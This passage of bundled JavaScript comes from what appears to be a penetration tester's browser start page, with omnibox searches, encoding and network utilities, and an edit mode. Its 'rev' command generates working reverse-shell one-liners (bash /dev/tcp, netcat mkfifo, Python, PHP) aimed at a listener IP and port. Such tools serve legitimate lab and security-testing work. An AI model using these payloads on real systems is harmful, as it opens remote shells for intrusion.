  "1433": "MSSQL", "1521": "Oracle DB", "2049": "NFS", "3306": "MySQL",
  "3389": "RDP", "5432": "PostgreSQL", "5900": "VNC", "5985": "WinRM HTTP",
  "6379": "Redis", "8080": "HTTP-Proxy", "8443": "HTTPS-Alt", "27017": "MongoDB"
};

function initSearch() {
  const q = document.getElementById('q');
  if (q) {
    q.addEventListener('input', (e) => renderOmniSuggestions(e.target.value));
    q.addEventListener('keydown', handleOmniKeydown);
    q.addEventListener('blur', () => setTimeout(closeOmniSuggestions, 120));
  }
  window.closeOmniSuggestions = closeOmniSuggestions;
}

function getAllSearchableItems() {
  const items = [];
  const bookmarksData = store.get('BOOKMARKS') || [];
  const dockData = store.get('DOCK') || [];
  const gmailsData = store.get('GMAILS') || [];
  const cheatSheets = store.get('CHEATS') || {};

  bookmarksData.forEach(col => {
    (col.links || []).forEach(l => {
      items.push({ type: col.title.replace(/^\/\/\s*/, ''), name: l.name, url: l.url });
    });
  });
  dockData.forEach(d => items.push({ type: 'DOCK', name: d.name, url: d.url }));
  gmailsData.forEach(g => {
    const addr = g.email || '';
    items.push({
      type: 'MAIL',
      name: `${g.name || 'Mailbox'}${addr ? ` (${addr})` : ''}`,
      url: g.url && g.url.trim()
        ? g.url.trim()
        : `https://mail.google.com/mail/?authuser=${encodeURIComponent(addr)}`,
    });
  });
  Object.keys(cheatSheets).forEach(k => {
    items.push({ type: 'CHEAT', name: `cheat ${k}`, cmd: `cheat ${k}` });
  });
  COMMANDS.forEach(c => {
    const usage = c.args.length ? `${c.name} ${c.args.join(' ')}` : c.name;
    items.push({ type: 'CMD', name: usage, desc: c.help, cmd: c.args.length ? `${c.name} ` : c.name, fillOnly: c.args.length > 0 });
  });
  return items;
}

const COMMANDS = [
  { name: 'help', aliases: ['?'], args: [], help: 'Open shortcuts & command reference' },
  { name: 'reset', args: [], help: 'Restore default sites, emails, dock & tools' },
  { name: 'set', args: ['<var>', '<value>'], help: 'Set a dynamic variable ({{var}})' },
  { name: 'unset', args: ['<var>'], help: 'Delete a dynamic variable' },
  { name: 'vars', args: [], help: 'List all active dynamic variables' },
  { name: 'add', args: ['<task>', '[!h|!m|!l]'], help: 'Add a todo task' },
  { name: 'focus', args: ['<mission>'], help: 'Set primary focus goal' },
  { name: 'pomo', args: ['[minutes]'], help: 'Start a Pomodoro timer' },
  { name: 'break', args: ['[minutes]'], help: 'Start a break timer' },
  { name: 'cheat', args: ['<name>'], help: 'Open a built-in or custom cheat-sheet' },
  { name: 'b64', args: ['<text>'], help: 'Base64 encode/decode' },
  { name: 'url', args: ['<text>'], help: 'URL encode/decode' },
  { name: 'hash', args: ['<text>'], help: 'Compute SHA-256 & SHA-1 hashes' },
  { name: 'jwt', args: ['<token>'], help: 'Decode JWT header & payload' },
  { name: 'uuid', args: [], help: 'Generate & copy UUID v4' },
  { name: 'pass', args: ['[len]'], help: 'Generate & copy secure password' },
  { name: 'epoch', args: ['[ts]'], help: 'Current Unix epoch or convert timestamp' },
  { name: 'hex', args: ['<val>'], help: 'Base converter or ASCII to hex' },
  { name: 'cidr', args: ['<ip/mask>'], help: 'Subnet / CIDR calculator' },
  { name: 'rev', args: ['<ip>', '<port>'], help: 'Generate reverse-shell payloads' },
  { name: 'port', args: ['<port>'], help: 'Look up common TCP/UDP port' },
  { name: 'chmod', args: ['<755|rwxr-xr-x>'], help: 'Convert Unix octal/symbolic permissions' },
  { name: 'json', args: ['<json>'], help: 'Validate and pretty-print JSON' },
  { name: 'theme', args: ['[name]'], help: 'Open Theme Studio or switch theme' },
  { name: 'clear', args: [], help: 'Clear focus mission & output overlay' },
  { name: 'ip', args: [], help: 'Fetch public IP via api.ipify.org' },
];

const BANG_META = {
  g: { label: 'Google', url: 'https://www.google.com/search?q=' },
  gh: { label: 'GitHub', url: 'https://github.com/search?q=' },
  yt: { label: 'YouTube', url: 'https://www.youtube.com/results?search_query=' },
  sh: { label: 'Shodan', url: 'https://www.shodan.io/search?query=' },
  ai: { label: 'ChatGPT', url: 'https://chatgpt.com/?q=' },
  cl: { label: 'Claude', url: 'https://claude.ai/new?q=' },
  px: { label: 'Perplexity', url: 'https://www.perplexity.ai/search?q=' },
  so: { label: 'StackOverflow', url: 'https://stackoverflow.com/search?q=' },
  mdn: { label: 'MDN', url: 'https://developer.mozilla.org/en-US/search?q=' },
  cve: { label: 'NVD CVE', url: 'https://nvd.nist.gov/vuln/search/results?form_type=Basic&results_type=overview&search_type=all&query=' },
  lc: { label: 'LeetCode', url: 'https://leetcode.com/problemset/?search=' },
  htb: { label: 'HackTheBox', url: 'https://www.google.com/search?q=site:hackthebox.com+' },
  thm: { label: 'TryHackMe', url: 'https://tryhackme.com/hacktivities?tab=search&value=' },
  ds: { label: 'DeepSeek', url: 'https://chat.deepseek.com/' },
};

function parseSearchInput(rawInput) {
  const raw = String(rawInput ?? '');
  const leadingTrimmed = raw.replace(/^\s+/, '');
  const firstSpace = leadingTrimmed.search(/\s/);
  if (firstSpace === -1) {
    return { raw, trimmed: leadingTrimmed.trim(), prefix: leadingTrimmed.toLowerCase(), query: '', rawArgs: '' };
  }
  const prefix = leadingTrimmed.slice(0, firstSpace).toLowerCase();
  const afterPrefix = leadingTrimmed.slice(firstSpace).replace(/^\s+/, '');
  const query = afterPrefix.trim().split(/\s+/).filter(Boolean).join(' ');
  return { raw, trimmed: leadingTrimmed.trim(), prefix, query, rawArgs: afterPrefix };
}

function renderOmniSuggestions(inputVal) {
  const box = document.getElementById('omni-suggestions');
  if (!box) return;
  const trimmed = String(inputVal || '').trim();
  if (!trimmed) {
    closeOmniSuggestions();
    return;
  }

  const qLower = trimmed.toLowerCase();
  const parsed = parseSearchInput(trimmed);
  const matches = [];
  if (BANG_META[parsed.prefix] && parsed.query) {
    const bang = BANG_META[parsed.prefix];
    const target = parsed.prefix === 'ds' ? bang.url : bang.url + encodeURIComponent(parsed.query);
    matches.push({
      type: 'BANG',
      name: `Search ${bang.label} for "${parsed.query}"`,
      url: target,
    });
  }
  getAllSearchableItems()
    .filter(item => item.name.toLowerCase().includes(qLower) || item.type.toLowerCase().includes(qLower))
    .slice(0, 6 - matches.length)
    .forEach(item => matches.push(item));

  if (matches.length === 0) {
    closeOmniSuggestions();
    return;
  }

  currentOmniItems = matches;
  omniSelectedIndex = -1;
  box.innerHTML = '';
  matches.forEach((m, idx) => {
    const div = document.createElement('div');
    div.className = 'omni-item';
    div.setAttribute('role', 'option');
    div.innerHTML = `
      <div class="omni-left">
        <span>${escapeHTML(m.name)}</span>
        <small style="color:var(--color-text-secondary)">${escapeHTML(m.url || m.cmd || '')}</small>
      </div>
      <span class="omni-badge">${escapeHTML(m.type)}</span>
    `;
    div.addEventListener('mousedown', (e) => {
      e.preventDefault();
      executeOmniItem(idx, e);
    });
    box.appendChild(div);
  });
  box.classList.add('show');

  window.currentOmniItems = currentOmniItems;
  window.omniSelectedIndex = omniSelectedIndex;
}

function closeOmniSuggestions() {
  const box = document.getElementById('omni-suggestions');
  if (box) box.classList.remove('show');
  currentOmniItems = [];
  omniSelectedIndex = -1;
  window.currentOmniItems = [];
  window.omniSelectedIndex = -1;
}

function setOmniSelection(nextIndex) {
  if (!currentOmniItems.length) return;
  omniSelectedIndex = ((nextIndex % currentOmniItems.length) + currentOmniItems.length) % currentOmniItems.length;
  window.omniSelectedIndex = omniSelectedIndex;
  const box = document.getElementById('omni-suggestions');
  if (!box) return;
  box.querySelectorAll('.omni-item').forEach((el, idx) => {
    const active = idx === omniSelectedIndex;
    el.classList.toggle('active', active);
    if (active) el.scrollIntoView({ block: 'nearest' });
  });
}

function handleOmniKeydown(e) {
  lastModifierEvent = (e.ctrlKey || e.metaKey) ? { ctrlKey: e.ctrlKey, metaKey: e.metaKey } : null;
  const isOpen = omniSelectedIndex >= 0 || currentOmniItems.length > 0;
  if (!isOpen) {
    const q = e.target;
    if (e.key === 'ArrowUp' && cmdHistory.length > 0) {
      e.preventDefault();
      if (historyIndex < cmdHistory.length - 1) historyIndex += 1;
      q.value = cmdHistory[cmdHistory.length - 1 - historyIndex];
      return;
    }
    if (e.key === 'ArrowDown' && historyIndex >= 0) {
      e.preventDefault();
      historyIndex -= 1;
      q.value = historyIndex >= 0 ? cmdHistory[cmdHistory.length - 1 - historyIndex] : '';
      return;
    }
    return;
  }
  if (e.key === 'ArrowDown') {
    e.preventDefault();
    setOmniSelection(omniSelectedIndex + 1);
  } else if (e.key === 'ArrowUp') {
    e.preventDefault();
    setOmniSelection(omniSelectedIndex - 1);
  } else if (e.key === 'Enter' && omniSelectedIndex >= 0) {
    e.preventDefault();
    executeOmniItem(omniSelectedIndex, e);
  } else if (e.key === 'Escape') {
    closeOmniSuggestions();
  }
}

function executeOmniItem(idx, event) {
  const item = currentOmniItems[idx];
  if (!item) return;
  closeOmniSuggestions();
  if (item.url) {
    if (!isSafeUrl(item.url)) {
      showToast('Unsafe URL blocked');
      return;
    }
    openLink(item.url, event);
  } else if (item.cmd) {
    const q = document.getElementById('q');
    if (q) {
      q.value = item.cmd;
      q.focus();
    }
    if (!item.fillOnly) handleSearch(new Event('submit'));
  }
}

function handleSearch(e) {
  if (e && e.preventDefault) e.preventDefault();
  const modEvent = lastModifierEvent;
  lastModifierEvent = null;
  const inputElem = document.getElementById('q');
  if (!inputElem) return;

  const parsed = parseSearchInput(inputElem.value);
  const input = parsed.trimmed;
  if (!input) return;
  if (cmdHistory[cmdHistory.length - 1] !== input) {
    cmdHistory.push(input);
    if (cmdHistory.length > 30) cmdHistory.shift();
  }
  historyIndex = -1;

  const vars = store.get('VARS') || {};
  const prefix = parsed.prefix;
  const query = (prefix === 'set' || prefix === 'unset') ? parsed.query : expandVars(parsed.query, vars);
  const rawArgs = (prefix === 'set' || prefix === 'unset') ? parsed.rawArgs : expandVars(parsed.rawArgs, vars);

  const clearInput = () => {
    inputElem.value = '';
    closeOmniSuggestions();
  };

  if (prefix === 'help' || prefix === '?') { clearInput(); toggleShortcutsModal(); return; }
  if (prefix === 'reset') { restoreDefaultSites(); clearInput(); return; }
  if (prefix === 'set') {
    const m = rawArgs.match(/^([a-zA-Z0-9_.-]+)\s+([\s\S]+)$/);
    if (!m) {
      showOverlay('VARIABLES USAGE', 'Usage: set <name> <value>\nExample: set ip 10.10.14.2\nThen use {{ip}} in cheat-sheets, snippets, or commands.');
      return;
    }
    const nextVars = store.get('VARS') || {};
    nextVars[m[1]] = m[2];
    store.set('VARS', nextVars);
    clearInput();
    showToast(`Variable set: {{${m[1]}}} = ${m[2]}`);
    return;
  }
  if (prefix === 'unset') {
    const name = query.trim();
    const nextVars = store.get('VARS') || {};
    if (!name || !Object.prototype.hasOwnProperty.call(nextVars, name)) {
      showToast(name ? `Variable not found: ${name}` : 'Usage: unset <name>');
      return;
    }
    delete nextVars[name];
    store.set('VARS', nextVars);
    clearInput();
    showToast(`Variable removed: {{${name}}}`);
    return;
  }
  if (prefix === 'vars') {
    const entries = Object.entries(vars);
    showOverlay('ENGAGEMENT VARIABLES', entries.length ? entries.map(([k, v]) => `{{${k}}} = ${v}`).join('\n') : 'No variables defined. Set one with: set ip 10.10.14.2');
    return;
  }
  if (prefix === 'add' && rawArgs) {
    const { text, prio } = parsePriority(rawArgs);
    const id = (typeof crypto !== 'undefined' && typeof crypto.randomUUID === 'function')
      ? crypto.randomUUID()
      : Date.now().toString(36) + Math.random().toString(36).slice(2, 9);
    const todos = store.get('TODOS') || [];
    todos.push({ id, text, prio, done: false });
    store.set('TODOS', todos);
    clearInput();
    showToast("Task Added");
    return;
  }
  if (prefix === 'focus' && rawArgs) {
    setFocus(rawArgs);
    clearInput();
    return;
  }
  if (prefix === 'pomo') {
    const mins = Math.min(180, Math.max(1, parseFloat(query) || 25));
    startCustomPomodoro(mins, "POMODORO");
    clearInput();
    return;
  }
  if (prefix === 'break') {
    const mins = Math.min(60, Math.max(1, parseFloat(query) || 5));
    startCustomPomodoro(mins, "BREAK");
    clearInput();
    return;
  }
  if (prefix === 'cheat') {
    const sheetKey = query.toLowerCase().trim();
    const cheatSheets = store.get('CHEATS') || {};
    if (sheetKey && cheatSheets[sheetKey]) {
      showOverlay(`CHEAT-SHEET // ${sheetKey.toUpperCase()}`, expandVars(cheatSheets[sheetKey], vars), sheetKey);
    } else {
      const available = Object.keys(cheatSheets).join(', ') || '(none yet)';
      showOverlay(
        "AVAILABLE CHEAT-SHEETS",
        `Type: cheat <name> (or add one with '+ Tool / Cheat' in Edit Mode ⌥G)\n\nAvailable: ${available}`,
        null
      );
    }
    closeOmniSuggestions();
    return;
  }
  if (prefix === 'b64' && rawArgs) {
    const encodeUtf8Base64 = (s) => {
      const bytes = new TextEncoder().encode(s);
      let bin = '';
      bytes.forEach(b => { bin += String.fromCharCode(b); });
      return btoa(bin);
    };
    let out = `Encoded: ${encodeUtf8Base64(rawArgs)}`;
    try {
      const bin = atob(rawArgs.trim());
      const bytes = Uint8Array.from(bin, c => c.charCodeAt(0));
      try {
        const text = new TextDecoder('utf-8', { fatal: true }).decode(bytes);
        out += `\nDecoded: ${text}`;
      } catch {
        const hexPreview = Array.from(bytes, b => b.toString(16).padStart(2, '0')).join(' ');
        out += `\nDecoded: (${bytes.length} binary bytes) ${hexPreview}`;
      }
    } catch (err) {
      out += `\nDecoded: (invalid base64)`;
    }
    showOverlay("BASE64 CODEC", out);
    return;
  }
  if (prefix === 'url' && rawArgs) {
    let out = `Encoded: ${encodeURIComponent(rawArgs)}`;
    try { out += `\nDecoded: ${decodeURIComponent(rawArgs)}`; } catch (err) { out += `\nDecoded: (invalid escape sequence)`; }
    showOverlay("URL CODEC", out);
    return;
  }
  if (prefix === 'hash' && rawArgs) {
    computeHashes(rawArgs);
    return;
  }
  if (prefix === 'jwt' && rawArgs) {
    try {
      const segs = rawArgs.trim().split('.');
      if (segs.length < 2) throw new Error('not a JWT');
      const decode = (s) => {
        const b64 = s.replace(/-/g, '+').replace(/_/g, '/');
        const padded = b64 + '='.repeat((4 - (b64.length % 4)) % 4);
        const bytes = Uint8Array.from(atob(padded), c => c.charCodeAt(0));
        return JSON.stringify(JSON.parse(new TextDecoder().decode(bytes)), null, 2);
      };
      showOverlay("JWT DECODER", `// HEADER:\n${decode(segs[0])}\n\n// PAYLOAD:\n${decode(segs[1])}`);
    } catch (err) {
      showOverlay("JWT ERROR", "Invalid JWT token format. Expected three base64url segments.");
    }
    return;
  }
  if (prefix === 'uuid') {
    const id = (crypto && typeof crypto.randomUUID === 'function')
      ? crypto.randomUUID()
      : 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, c => {
          const r = Math.random() * 16 | 0;
          return (c === 'x' ? r : (r & 0x3 | 0x8)).toString(16);
        });
    copyText(id, "UUID v4 Copied");
    showOverlay("UUID GENERATOR", id);
    return;
  }
  if (prefix === 'pass') {
    const len = Math.min(128, Math.max(8, parseInt(query, 10) || 20));
    const chars = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%^&*()-_=+[]{}";
    const arr = new Uint32Array(len);
    if (crypto && crypto.getRandomValues) {
      crypto.getRandomValues(arr);
    } else {
      for (let i = 0; i < len; i++) arr[i] = Math.floor(Math.random() * 0xffffffff);
    }
    const pwd = Array.from(arr, x => chars[x % chars.length]).join('');
    copyText(pwd, `${len}-char Password Copied`);
    showOverlay("HIGH-ENTROPY PASSWORD", pwd);
    return;
  }
  if (prefix === 'epoch') {
    if (!query) {
      const nowMs = Date.now();
      showOverlay(
        "UNIX EPOCH",
        `Current Epoch (s):  ${Math.floor(nowMs / 1000)}\nCurrent Epoch (ms): ${nowMs}\nISO: ${new Date(nowMs).toISOString()}`
      );
    } else {
      let ts = Number(query);
      if (!Number.isFinite(ts)) {
        showOverlay("EPOCH ERROR", "Enter a numeric Unix timestamp.");
        return;
      }
      if (Math.abs(ts) < 1e12) ts *= 1000;
      const d = new Date(ts);
      if (Number.isNaN(d.getTime())) {
        showOverlay("EPOCH ERROR", "Timestamp out of valid Date range.");
        return;
      }
      showOverlay(
        "EPOCH CONVERTER",
        `Input:  ${query}\nLocal:  ${d.toString()}\nUTC:    ${d.toUTCString()}\nISO:    ${d.toISOString()}`
      );
    }
    return;
  }
  if (prefix === 'hex' && rawArgs) {
    const trimmed = rawArgs.trim();
    const num = Number(trimmed);
    if (Number.isInteger(num) && trimmed !== '') {
      const sign = num < 0 ? '-' : '';
      const abs = Math.abs(num);
      showOverlay("NUMBER BASE CONVERTER", `Decimal: ${num}\nHex:     ${sign}0x${abs.toString(16).toUpperCase()}\nBinary:  ${sign}0b${abs.toString(2)}\nOctal:   ${sign}0o${abs.toString(8)}`);
    } else {
      const hexStr = Array.from(new TextEncoder().encode(rawArgs), b => b.toString(16).padStart(2, '0')).join(' ');
      showOverlay("UTF-8 TO HEX", hexStr);
    }
    return;
  }
  if (prefix === 'cidr' && rawArgs) {
    showOverlay("SUBNET / CIDR CALCULATOR", calculateCidr(rawArgs));
    return;
  }
  if (prefix === 'rev') {
    const [ip, port] = query.split(/\s+/);
    showOverlay("OFFSEC REVERSE SHELL GENERATOR", generateRevShells(ip || '10.10.14.2', port || '4444'));
    return;
  }
  if (prefix === 'port' && query) {
    const tokens = query.split(/[\s,]+/).filter(Boolean);
    const lines = tokens.map(tok => {
      if (commonPorts[tok]) return `[Port ${tok}] -> ${commonPorts[tok]}`;
      const matches = Object.entries(commonPorts).filter(([, svc]) => svc.toLowerCase().includes(tok.toLowerCase()));
      if (matches.length) return matches.map(([p, svc]) => `[Port ${p}] -> ${svc}`).join('\n');
      return `[Port ${tok}] -> Unknown / Unassigned Port`;
    });
    showOverlay("PORT LOOKUP", lines.join('\n'));
    return;
  }
  if (prefix === 'chmod' && rawArgs) {
    showOverlay("CHMOD CONVERTER", convertChmod(rawArgs));
    return;
  }
  if (prefix === 'json' && rawArgs) {
    showOverlay("JSON FORMATTER", formatJsonPretty(rawArgs));
    return;
  }
  if (prefix === 'theme') {
    if (!query) {
      closeCheatOverlay();
      clearInput();
      toggleThemeModal();
    } else {
      const matched = applyThemeByQuery(query);
      if (matched) {
        clearInput();
      } else {
        showToast(`Theme not found: ${query}`);
      }
    }
    return;
  }
  if (prefix === 'clear') {
    closeCheatOverlay();
    if (store.get('FOCUS')) {
      clearFocus();
    } else {
      showToast('Cleared');
    }
    clearInput();
    return;
  }
  if (prefix === 'ip') {
    showOverlay("NETWORK TELEMETRY", "Fetching public IP...");
    if (!navigator.onLine) {
      showOverlay("NETWORK TELEMETRY", "Offline — cannot fetch public IP.");
      return;
    }
    fetch('https://api.ipify.org?format=json', { cache: 'no-store' })
      .then(r => {
        if (!r.ok) throw new Error(`HTTP ${r.status}`);
        return r.json();
      })
      .then(d => showOverlay("NETWORK TELEMETRY", `Public IP: ${d.ip}\nTimezone:  ${Intl.DateTimeFormat().resolvedOptions().timeZone}`))
      .catch(() => showOverlay("NETWORK TELEMETRY", "Failed to fetch public IP."));
    return;
  }

  const calc = evaluateExpression(input);
  if (calc !== null) {
    showOverlay("CALCULATOR", `${input} = ${calc}`);
    return;
  }

  closeCheatOverlay();
  closeOmniSuggestions();

  const bangs = {
    g: BANG_META.g.url,
    gh: BANG_META.gh.url,
    yt: BANG_META.yt.url,
    sh: BANG_META.sh.url,
    ai: BANG_META.ai.url,
    cl: BANG_META.cl.url,
    px: BANG_META.px.url,
    so: BANG_META.so.url,
    mdn: BANG_META.mdn.url,
    cve: BANG_META.cve.url,
    lc: BANG_META.lc.url,
    htb: BANG_META.htb.url,
    thm: BANG_META.thm.url,
  };

  let targetUrl;
  if (prefix === 'ds' && !query) {
    targetUrl = 'https://chat.deepseek.com/';
  } else if (bangs[prefix] && query) {
    targetUrl = bangs[prefix] + encodeURIComponent(query);
  } else {
    targetUrl = 'https://www.google.com/search?q=' + encodeURIComponent(input);
  }

  inputElem.value = '';
  openLink(targetUrl, modEvent || undefined);
}

/**
 * Safely evaluate a numeric arithmetic expression without eval/Function.
 * Returns null when the input is not a pure arithmetic expression.
 */
function evaluateExpression(input) {
  if (/^\d{4}-\d{2}-\d{2}$/.test(String(input ?? '').trim())) return null;
  const expr = input.replace(/\^/g, '**');
  if (!/^[\d\s+\-*/().%*]+$/.test(expr)) return null;
  if (!/[+\-*/%]/.test(expr)) return null;
  if (!/^[\d\s+\-*/().%*]+$/.test(expr.replace(/\*\*/g, '*'))) return null;

  const tokens = expr.match(/\d+(?:\.\d+)?|\.\d+|\*\*|[+\-*/()%]/g);
  if (!tokens || tokens.join('') !== expr.replace(/\s+/g, '')) return null;

  let pos = 0;
  const peek = () => tokens[pos];
  const next = () => tokens[pos++];

  function parseExpression() {
    let value = parseTerm();
    while (peek() === '+' || peek() === '-') {
      const op = next();
      const rhs = parseTerm();
      value = op === '+' ? value + rhs : value - rhs;
    }
    return value;
  }

  function parseTerm() {
    let value = parseUnary();
    while (peek() === '*' || peek() === '/' || peek() === '%') {
      const op = next();
      const rhs = parseUnary();
      if (op === '*') value *= rhs;
      else if (op === '/') value /= rhs;
      else value %= rhs;
    }
    return value;
  }

  function parseUnary() {
    if (peek() === '-') { next(); return -parseUnary(); }
    if (peek() === '+') { next(); return parseUnary(); }
    return parsePower();
  }

  function parsePower() {
    const base = parsePrimary();
    if (peek() === '**') {
      next();
      return Math.pow(base, parseUnary());
    }
    return base;
  }

  function parsePrimary() {
    const tok = next();
    if (tok === undefined) throw new Error('unexpected end');
    if (tok === '(') {
      const value = parseExpression();
      if (next() !== ')') throw new Error('missing )');
      return value;
    }
    const n = Number(tok);
    if (!Number.isFinite(n)) throw new Error('bad number');
    return n;
  }

  try {
    const result = parseExpression();
    if (pos !== tokens.length) return null;
    if (!Number.isFinite(result)) return null;
    return Number.isInteger(result) ? String(result) : String(Math.round(result * 1e10) / 1e10);
  } catch (err) {
    return null;
  }
}


function calculateCidr(cidrStr) {
  const match = cidrStr.trim().match(/^(\d{1,3}(?:\.\d{1,3}){3})\/(\d{1,2})$/);
  if (!match) return "Usage: cidr <ip>/<mask> (e.g., cidr 192.168.1.0/24)";
  const ipParts = match[1].split('.').map(Number);
  const prefix = parseInt(match[2], 10);
  if (ipParts.some(p => p < 0 || p > 255) || prefix < 0 || prefix > 32) return "Invalid IP or CIDR prefix.";

  const ipInt = (((ipParts[0] << 24) | (ipParts[1] << 16) | (ipParts[2] << 8) | ipParts[3]) >>> 0);
  const mask = prefix === 0 ? 0 : (0xffffffff << (32 - prefix)) >>> 0;
  const net = (ipInt & mask) >>> 0;
  const bcast = (net | (~mask >>> 0)) >>> 0;
  const toIp = n => [(n >>> 24) & 255, (n >>> 16) & 255, (n >>> 8) & 255, n & 255].join('.');

  let firstIp;
  let lastIp;
  let hosts;
  if (prefix === 32) {
    firstIp = lastIp = toIp(net);
    hosts = 1;
  } else if (prefix === 31) {
    firstIp = toIp(net);
    lastIp = toIp(bcast);
    hosts = 2;
  } else {
    firstIp = toIp(net + 1);
    lastIp = toIp(bcast - 1);
    hosts = Math.pow(2, 32 - prefix) - 2;
  }

  return [
    `CIDR: ${cidrStr}`,
    `Netmask:   ${toIp(mask)}`,
    `Wildcard:  ${toIp(~mask >>> 0)}`,
    `Network:   ${toIp(net)}`,
    `Broadcast: ${toIp(bcast)}`,
    `First IP:  ${firstIp}`,
    `Last IP:   ${lastIp}`,
    `Usable Hosts: ${hosts.toLocaleString()}`,
  ].join('\n');
}

function generateRevShells(ip = "10.10.14.2", port = "4444") {
  const safeIp = /^[0-9a-fA-F:.]{1,45}$/.test(ip) ? ip : '10.10.14.2';
  const safePort = /^\d{1,5}$/.test(port) ? port : '4444';
  return `REVERSE SHELL PAYLOADS (${safeIp}:${safePort}):

[Bash -i]
bash -i >& /dev/tcp/${safeIp}/${safePort} 0>&1

[Bash 196]
0<&196;exec 196<>/dev/tcp/${safeIp}/${safePort}; sh <&196 >&196 2>&196

[Netcat mkfifo]
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc ${safeIp} ${safePort} >/tmp/f

[Python3]
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("${safeIp}",${safePort}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("sh")'

[PHP exec]
php -r '\\$sock=fsockopen("${safeIp}",${safePort});exec("sh <&3 >&3 2>&3");'`;
}

function toHex(buffer) {
  return Array.from(new Uint8Array(buffer)).map(x => x.toString(16).padStart(2, '0')).join('');
}

async function computeHashes(text) {
  if (!crypto || !crypto.subtle) {
    showOverlay("CRYPTO HASHES", "Web Crypto unavailable. Open this page over http(s) or localhost to use hash generation.");
    return;
  }
  const enc = new TextEncoder().encode(text);
  try {
    const [buf256, buf1] = await Promise.all([
      crypto.subtle.digest('SHA-256', enc),
      crypto.subtle.digest('SHA-1', enc),
    ]);
    showOverlay("CRYPTO HASHES", `Input:   ${text}\nSHA-256: ${toHex(buf256)}\nSHA-1:   ${toHex(buf1)}`);
  } catch (err) {
    showOverlay("CRYPTO HASHES", "Hashing failed in this browser context.");
  }
}

function convertChmod(raw) {
  const s = String(raw || '').trim();
  if (/^[0-7]{3,4}$/.test(s)) {
    const padded = s.padStart(4, '0');
    const [sp, u, g, o] = padded.split('').map(Number);
    const tri = (val, specialBit, sCharLower, sCharUpper) => {
      const r = (val & 4) ? 'r' : '-';
      const w = (val & 2) ? 'w' : '-';
      let x = (val & 1) ? 'x' : '-';
      if (specialBit) x = (val & 1) ? sCharLower : sCharUpper;
      return r + w + x;
    };
    const sym = tri(u, sp & 4, 's', 'S') + tri(g, sp & 2, 's', 'S') + tri(o, sp & 1, 't', 'T');
    return [
      `Octal:    ${s} (0${padded})`,
      `Symbolic: -${sym}`,
      `Owner:    ${tri(u, sp & 4, 's', 'S')} (${u})`,
      `Group:    ${tri(g, sp & 2, 's', 'S')} (${g})`,
      `Other:    ${tri(o, sp & 1, 't', 'T')} (${o})`,
    ].join('\n');
  }
  const clean = s.length === 10 && /^[-dlcbps]/.test(s) ? s.slice(1) : s;
  if (/^[r-][w-][xsS-][r-][w-][xsS-][r-][w-][xtT-]$/.test(clean)) {
    const seg = (str, spBit, l, u) => {
      let n = (str[0] === 'r' ? 4 : 0) + (str[1] === 'w' ? 2 : 0);
      let sp = 0;
      if (str[2] === 'x') n += 1;
      else if (str[2] === l) { n += 1; sp = spBit; }
      else if (str[2] === u) { sp = spBit; }
      return [n, sp];
    };
    const [u, su] = seg(clean.slice(0, 3), 4, 's', 'S');
    const [g, sg] = seg(clean.slice(3, 6), 2, 's', 'S');
    const [o, so] = seg(clean.slice(6, 9), 1, 't', 'T');
    const sp = su + sg + so;
    const oct = sp ? `${sp}${u}${g}${o}` : `${u}${g}${o}`;
    return `Symbolic: -${clean}\nOctal:    ${oct} (0${sp}${u}${g}${o})`;
  }
  return 'Usage: chmod <octal|symbolic> (e.g., chmod 755 or chmod rwxr-xr-x)';
}

function formatJsonPretty(raw) {
  try {
    const parsed = JSON.parse(raw);
    return JSON.stringify(parsed, null, 2);
  } catch (e) {
    return `Invalid JSON: ${e.message}`;
  }
}
    exports["initSearch"] = initSearch;
    exports["COMMANDS"] = COMMANDS;
    exports["parseSearchInput"] = parseSearchInput;
    exports["closeOmniSuggestions"] = closeOmniSuggestions;
    exports["handleSearch"] = handleSearch;
    exports["evaluateExpression"] = evaluateExpression;
    exports["calculateCidr"] = calculateCidr;
    exports["generateRevShells"] = generateRevShells;
    exports["convertChmod"] = convertChmod;
    exports["formatJsonPretty"] = formatJsonPretty;
  });

  __def("edit", function (module, exports, __req) {
    "use strict";
    var core = __req("core");
    var showToast = core.showToast;
    var hero = __req("hero");
    var saveHeroText = hero.saveHeroText;
    var dock = __req("dock");
    var renderDock = dock.renderDock;
    var bookmarks = __req("bookmarks");
    var renderBookmarks = bookmarks.renderBookmarks;
    var gmail = __req("gmail");
    var renderGmails = gmail.renderGmails;
    var tools = __req("tools");
    var renderQuickTools = tools.renderQuickTools;

/**
 * Edit Mode Module - Toggle edit mode for all editable elements
 */








let isEditMode = false;

const EDITABLE_IDS = ['greeting', 'subline-text', 'prompt-user', 'prompt-path', 'prompt-hash'];

function initEditMode() {
  window.isEditMode = false;
}

function renderAll() {
  renderBookmarks();
  renderDock();
  renderGmails();
  renderQuickTools();
}

function toggleEditMode() {
  isEditMode = !isEditMode;
  window.isEditMode = isEditMode;
  document.body.classList.toggle('edit-mode', isEditMode);

  const btn = document.getElementById('edit-mode-btn');
  const hintBtn = document.querySelector('#hint button[onclick*="toggleEditMode"]');
  if (hintBtn) hintBtn.setAttribute('aria-pressed', String(isEditMode));

  if (isEditMode) {
    if (btn) {
      btn.classList.add('active');
      btn.innerHTML = '💾';
      btn.title = 'Save Changes (⌥G)';
    }
    EDITABLE_IDS.forEach(id => {
      const el = document.getElementById(id);
      if (el) el.setAttribute('contenteditable', 'true');
    });
    showToast('Edit Mode ON — Click any Site, Dock App, Email, Tool or Text to Edit!');
  } else {
    if (btn) {
      btn.classList.remove('active');
      btn.innerHTML = '✏️';
      btn.title = 'Enter Edit Mode (⌥G)';
    }
    EDITABLE_IDS.forEach(id => {
      const el = document.getElementById(id);
      if (el) el.removeAttribute('contenteditable');
    });
    if (document.activeElement && typeof document.activeElement.blur === 'function') {
      document.activeElement.blur();
    }
    saveHeroText();
    showToast('✔ All Customizations Saved');
  }

  renderAll();
}
    exports["initEditMode"] = initEditMode;
    exports["toggleEditMode"] = toggleEditMode;
  });

  __def("keyboard", function (module, exports, __req) {
    "use strict";
    var zen = __req("zen");
    var toggleZenMode = zen.toggleZenMode;
    var timer = __req("timer");
    var togglePomodoro = timer.togglePomodoro;
    var closeFocusPopover = timer.closeFocusPopover;
